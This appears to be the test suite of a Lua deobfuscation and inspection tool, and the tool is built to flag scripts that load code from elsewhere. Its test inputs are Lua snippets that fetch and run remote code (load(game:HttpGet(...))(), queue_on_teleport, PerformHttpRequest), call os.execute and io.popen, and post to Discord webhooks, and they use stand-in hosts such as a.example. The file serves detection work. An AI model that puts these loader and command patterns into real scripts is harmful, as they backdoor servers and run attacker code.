    ['parameters that are something else', '(function(env) env = mine env.load("x") end)(_G);\n(function(env) env.load("x") end)();\n' +
      '(function(a, env) env.load("x") end)(f())\nlocal function run(env) env.load("x") end\nrun(mine)', ''],
    ['tables of the script', 'local M = { env = _G, http = require("socket.http") }\nM.env.load("x")()\nM.run = loadstring\nM.run("y")()\n' +
      'M.http.request(url)\nfunction M.load(x) end\nM.load("x")', `code load 2 ${S}; code loadstring 3 ?; code loadstring 4 ${S}`],
    ['tables that inherit the environment', `local env = setmetatable({}, { __index = _G })\nenv.load(env.request("${A}").Body)()\nlocal own = {}\n` +
      'setmetatable(own, { __index = getfenv(0) })\nown.load("x")()\nown[a .. b]()', `code load 2 ${A}; code load 5 ${S}; hidden _G[...] 6`],
    ['a table that inherits keeps what it gets', 'local env = setmetatable({}, { __index = _G })\nenv.code = "x"\nload(code)()\n' +
      `env.request = mine\nload(env.request("${A}").Body)()\nlocal other = setmetatable({ request = mine }, { __index = _G })\nload(other.request("${A}").Body)()`,
      'code load 3 ?; code load 5 ?; code load 7 ?'],
    ['a table that inherits and gets any field', `local env = setmetatable({}, { __index = _G })\nfor k, v in pairs(own) do env[k] = v end\n` +
      `load(env.request("${A}").Body)()\nlocal other = setmetatable({}, { __index = _G })\nfill(other)\nload(other.request("${A}").Body)()`,
      'code load 3 ?; code load 6 ?; hidden _G[...] 2'],
    ['rawget', `rawget(_G, "loadstring")(${get})()\nrawget(os, "execute")("x")\nrawget(_G, a .. b)()\nrawget(mine, "load")("x")\nrawget(t, key)`,
      `code loadstring 1 ${A}; command os.execute 2; hidden _G[...] 3`],
    ['a text that a loader gets', `load([[PerformHttpRequest("${A}", function(_, b) load(b)() end)\nos.execute("x")]])()`,
      `code load 1 ${S}; code load 1 ${A}; command os.execute 1`],
    ['a text for the next server', `local queue = queue_on_teleport\nqueue('loadstring(${get})()')`,
      `code queue_on_teleport 1 ${S}; code loadstring 1 ${A}`],
    ['a text in a variable, for two loaders', `local code = [[os.execute("x")]]\nlocal function run(c) load(c)() end\nrun(code)\nload(code)()`,
      `code load 2 ${S}; code load 4 ${S}; command os.execute 2`],
    ['a text of several parts, and one of two texts', 'local a = "os.exe"\nload(a .. "cute(" .. 1 .. ")")()\nload(b and "io.popen(1)" or "x()")()',
      `code load 2 ${S}; code load 3 ${S}; command os.execute 2; command io.popen 3`],
    ['a text with a part that can be another', `local url = config.url or "${A}"\nqueue_on_teleport('load(game:HttpGet("' .. url .. '"))()')`,
      'code queue_on_teleport 2 ?'],
    ['a text in a text', 'load([==[load([[os.execute("x")]])()]==])()', `code load 1 ${S}; command os.execute 1`],
    ['a text that loads itself', 'code = "load(code)() os.execute(1)"\nload(code)()', `code load 2 ${S}; command os.execute 2`],
    ['texts that are no scripts', 'load("os.execute(")()\nloadfile("os.execute(1)")\nprint("os.execute(1)")\nload(a .. "os.execute(1)")()',
      `code load 1 ${S}; code loadfile 2 file "os.execute(1)"; code load 4 ?`],
    ['a text and the script have the same variables', `code = "x"\nload([[code = ${get}]])()\nload(code)()`, `code load 2 ${S}; code load 3 ${A}`],
    ['a text uses what the script replaces', `function request(o) return mine() end\nload([[load(request("${A}"))()]])()\n` +
      `queue_on_teleport([[load(request("${A}"))()]])`, `code load 2 ${S}; code load 2 ?; code queue_on_teleport 3 ${S}; code load 3 ${A}`],
    ['a text with an environment of its own', `load([[load(request("${A}"))()]], "x", "t", { request = mine })()`, `code load 1 ${S}; code load 1 ?`],
    ['a text with an environment that others give', `local function run(code, ...) return load(code, ...) end\nrun([[load(request("${A}"))()]], ...)`,
      `code load 1 ${S}; code load 1 ?`],
    ['one text for a loader with an environment and for the next server', `local code = [[load(request("${A}"))()]]\n` +
      'load(code, "x", "t", mine)()\nqueue_on_teleport(code)', `code load 2 ${S}; code load 2 ?; code queue_on_teleport 3 ${S}; code load 3 ${A}`],
    ['a text whose environment is changed', `setfenv(load([[load(request("${A}"))()]]), { request = mine })()`, `code load 1 ${S}; code load 1 ?`],
    ['fields under their own names', `local load, print in _G\nload(${get})()\nlocal execute in os\nexecute("x")\nlocal remove in table\nremove(t)`,
      `code load 1 ${A}; command os.execute 3`],
    ['fields that get other values', 'local load, loadstring in _G\nload, loadstring = f()\nload("x")', 'code load 1 ?; code loadstring 1 ?'],
    ['HttpService through a copy of the reference', `local web = cloneref(game:GetService("HttpService"))\nload(web:GetAsync("${A}"))()\n` +
      'local copy = cloneref or clonereference or function(x) return x end\nlocal other = copy(game:FindService("HttpService"))\n' +
      `load(other:GetAsync("${A}"))()\nload(game:FindFirstChildOfClass("HttpService"):GetAsync("${A}"))()\nload(store:GetAsync("${A}"))()`,
      `code load 2 ${A}; code load 5 ${A}; code load 6 ${A}; code load 7 ?`],
    ['a copy of a method', `local get = clonefunction(game.HttpGet)\nload(get(game, "${A}"))()\nlocal function change(x) return y end\n` +
      `load(change(${get}))()`,
      `code load 2 ${A}; code load 4 ?`],
    ['a copy that is none', `function clonefunction(f) return mine end\nload(clonefunction(request)("${A}").Body)()`, 'code load 2 ?'],
    ['an environment that the script makes itself', `getgenv = function() return mine end\nload(getgenv().request("${A}").Body)()\n` +
      `getfenv = getfenv or function() return _G end\nload(getfenv().request("${A}").Body)()`, `code load 2 ?; code load 4 ${A}`],
    ['a copy with a default', 'cloneref = cloneref or function(x) return x end\nlocal web = cloneref(game:GetService("HttpService"))\n' +
      `load(web:GetAsync("${A}"))()`, `code load 3 ${A}`],
    ['a text that replaces a function', `load([[function request(o) return mine() end]])()\nload(request("${A}").Body)()`,
      `code load 1 ${S}; code load 2 ?`],
    ['modules that are loaded already', 'package.loaded.os.execute("x")\npackage.loaded["my.load"] = nil', 'command os.execute 1'],
    ['a choice of loaders', `(syn and syn.queue_on_teleport or queue_on_teleport)(${get})`,
      `code syn.queue_on_teleport 1 ${A}; code queue_on_teleport 1 ${A}`],
  ]) {
    const got = told(source);
    suite.check(`names: ${label}`, got === expected, `${got}\n    expected ${expected}`);
  }
  for (const [label, source, expected] of [
    ['a chat in two parts', 'send("https://" .. "discord.com/api/webhooks/123/abc")\nsend("https://discord.com/api/" .. "webhooks/456/abc")\n' +
      'local base, host = "discord.com", "https://discord.com"\nsend("https://" .. base .. "/api/webhooks/789/abc")\n' +
      'send(host .. "/api/webhooks/12/abc")',
      'chat https://discord.com/api/webhooks/123/abc 1; chat https://discord.com/api/webhooks/456/abc 2; ' +
      'chat https://discord.com/api/webhooks/789/abc 4; chat https://discord.com/api/webhooks/12/abc 5; address https://discord.com 3'],
    ['a chat of a host that is not known', 'send("https://" .. host .. "/api/webhooks/123/" .. key)\nsend("https://" .. host .. "/run")',
      'chat https://\u2026/api/webhooks/123/\u2026 1'],
    ['an address in several parts', 'local id = "x"\nget("https://a.example/" .. id)\nget("https://b.example/" .. key .. "/x")\n' +
      'get("https://" .. (c and "c" or "d") .. ".example/")\nget("https://e.example/" .. key .. "https://f.example/")',
      'address https://a.example/x 2; address https://b.example/ 3; address https://c.example/ 4; address https://d.example/ 4; ' +
      'address https://e.example/ 5; address https://f.example/ 5'],
    ['an address of a format', 'send(("https://%s/api/webhooks/%s"):format("discord.com", "123/abc"))\n' +
      'get(string.format("https://a.example/%s", key))',
      'chat https://discord.com/api/webhooks/123/abc 1; address https://a.example/%s 2'],
    ['a long address keeps its end', `get("https://a.example/${'x/'.repeat(200)}" .. key)`,
      `data 418 characters 1; address https://a.example/${'x/'.repeat(200)} 1`],
    ['what stands inside of the parts', 'get("https://a.example/" .. load(b) .. f(function() os.execute("x") end))',
      'code load 1; command os.execute 1; address https://a.example/ 1'],
  ]) {
    const got = readable(found(source));
    suite.check(`names: ${label}`, got === expected, `${got}\n    expected ${expected}`);
  }
  const interpolated = readable(found('print(`https://{host}/api/webhooks/123/abc`)\n' +
    'print(`https://discord.com/api/{"webhooks/45/abc"}`, `{load}`)', 'luau'));
  suite.check('names: a chat in an interpolated string', interpolated === 'code load 2; chat https://\u2026/api/webhooks/123/abc 1; ' +
    'chat https://discord.com/api/webhooks/45/abc 2', interpolated);
  const twice = found(`load([[get("${A}")]])()\nlocal code = [[get("https://b.example/") get("https://b.example/")]]\nload(code)()`);
  suite.check('names: an address in a text is told once', twice === `code load 1; code load 3; address ${A} 1; address https://b.example/ 2`, twice);
  const text = 'x = 1 '.repeat(20000), started = Date.now();
  const many = found(`local code = [[${text} os.execute(1)]]\n${'load(code)()\n'.repeat(300)}`);
  suite.check('names: a text for many loaders is read once', many.endsWith('code load 301; command os.execute 2') && Date.now() - started < 3000,
    `${Date.now() - started} ms`);
  const deep = found(`os.execute(1)\nload([[x = ${'('.repeat(3000)}1${')'.repeat(3000)}]])()`);
  suite.check('names: a text that is nested too deep hides nothing', deep.startsWith('code load 2; command os.execute 1'), deep);
}

/** The end of a run over many scripts. */
function testSummary() {
  const code = (line, from) => ({ what: 'code', name: 'load', line, text: 'load(x)', from }), web = { what: 'web', name: 'request', line: 1, text: 'request(x)' };
  const PROOF = 'Names can be built at run time, so a script can reach more than its list says.';
  const entries = [
    { input: 'shop/server.lua', state: 'plain', findings: [web, code(12, 'https://a.example/\xe2\x80\xa6'), code(13, 'text in the script')] },
    { input: 'a.lua', state: 'ok', findings: [code(1, 'text built at run time')] },
    { input: 'b.lua', state: 'failed' },
    { input: 'c.lua', state: 'ok', findings: [code(2, 'event "x\x1b[2J"'), { ...code(14), text: 'load(\x1b[2Jx)  <- b.lua' }] },
  ];
  const text = summary(entries, 1000, true);
  suite.check('the summary says who loads code from elsewhere', text === '3 of 4 scripts inspected completely, 1 failed (1.0 s)\n2 scripts load code from elsewhere:\n' +
    `  shop/server.lua:12  https://a.example/\u2026\n  c.lua:2             event "x [2J"\n1 script loads code, and the tool cannot tell from where:\n` +
    `  c.lua:14  load( [2Jx)  < - b.lua\n${PROOF}`, JSON.stringify(text));
  const none = summary(entries.slice(1, 3), 1000, true);
  suite.check('and nothing when nobody does', none === `1 of 2 scripts inspected completely, 1 failed (1.0 s)\n${PROOF}`, none);
  const long = summary([{ input: 'a.lua', state: 'ok', findings: Array.from({ length: 50 }, (_, i) => code(i + 1, 'a file')) }], 1000, true).split('\n');
  suite.check('a long summary is cut', long.length === 44 && long[1] === '1 script loads code from elsewhere:' && long[42] === '  and 10 more places, see --report', long[42]);
  suite.check('results have no such summary', summary(entries, 1000) === '3 of 4 scripts recovered completely, 1 failed (1.0 s)');
  const lines = [findingLines({ findings: [] }, true), findingLines({ findings: [], state: 'incomplete' }, true)].join('\n');
  suite.check('of many scripts only the summary says that nothing is proved',
    lines === '  found nothing that reaches outside\n  found nothing that reaches outside; gaps were not searched, so this is no proof', lines);
}

function testProgram() {
  for (const argv of [['a.lua', '--inspect', '--out', 'b.lua'], ['a.lua', '--inspect', '--verify']]) {
    let message = 'no error';
    try { parseArguments(argv); } catch (error) { if (!(error instanceof UsageError)) throw error; ({ message } = error); }
    suite.check(argv.slice(1).join(' '), /^--inspect writes no result/.test(message), message);
  }
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'deobf-inspect-'));
  try {
    const source = 'PerformHttpRequest("https://a.example/x", function(status, body)\n  if status == 200 then load(body)() end\nend)\n';
    fs.writeFileSync(path.join(dir, 'protected.lua'), generate(source, { seed: 3, style: 'v14', host: 'fivem' }), 'latin1');
    fs.writeFileSync(path.join(dir, 'open.lua'), `-- This script is protected by copyright. All rights reserved. \u00f3\n${source}`);
    fs.writeFileSync(path.join(dir, 'icon.lua'), `-- passwords are encrypted with SHA256 here\nlocal icon = "${'QUJD'.repeat(500)}"\n` +
      `load(game:HttpGet("https://a.example/\u00f3" .. id))()\n`);
    fs.writeFileSync(path.join(dir, 'other.lua'), '--[[ This file was protected with MoonSec V3 ]]\nprint("hi")\n');
    const run = spawnSync(process.execPath, [path.join(__dirname, '../deob.js'), '.', '--inspect', '--report', 'report.json'], { encoding: 'utf8', cwd: dir });
    const entries = Object.fromEntries(JSON.parse(fs.readFileSync(path.join(dir, 'report.json'), 'utf8')).map(entry => [entry.input, entry]));
    for (const name of ['protected.lua', 'open.lua']) {
      const { findings, output } = entries[name], what = findings.map(f => f.what).join();
      suite.check(name, what === 'code,web,address' && output === null, JSON.stringify(entries[name], null, 1));
    }
    suite.check('a script without protection is no failure', entries['open.lua'].state === 'plain' && entries['open.lua'].unprotected === true && !entries['protected.lua'].unprotected);
    suite.check('a comment about a cipher names no protector', entries['icon.lua'].state === 'plain', JSON.stringify(entries['icon.lua'], null, 1));
    suite.check('the report says where code comes from', entries['protected.lua'].findings[0].from === 'https://a.example/x' &&
      entries['icon.lua'].findings[0].from === 'https://a.example/\u00f3\u2026',
      JSON.stringify([entries['protected.lua'], entries['icon.lua']], null, 1));
    suite.check('a script of another protector is one', run.status === 1 && entries['other.lua'].state === 'failed' && !entries['other.lua'].findings, run.stdout);
    suite.check('no source is written', fs.readdirSync(dir).sort().join() === 'icon.lua,open.lua,other.lua,protected.lua,report.json', fs.readdirSync(dir).join());
    const elsewhere = /^3 scripts load code from elsewhere:\n {2}icon\.lua:3 .*\n {2}open\.lua:3 +https:\/\/a\.example\/x\n {2}protected\.lua:3 +https:\/\/a\.example\/x$/m;
    suite.check('and once more all together', elsewhere.test(run.stdout), run.stdout);
    suite.check('the places are printed', /^ {2}loads code +line \d+ +.*load\(body\)/m.test(run.stdout) && run.stdout.includes('3 of 4 scripts inspected completely, 1 failed'), run.stdout);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

testFindings();
testOrigins();
testChanges();
testCalls();
testSeveralNames();
testEffort();
testTexts();
testLines();
testNames();
testSummary();
testProgram();
suite.finish();
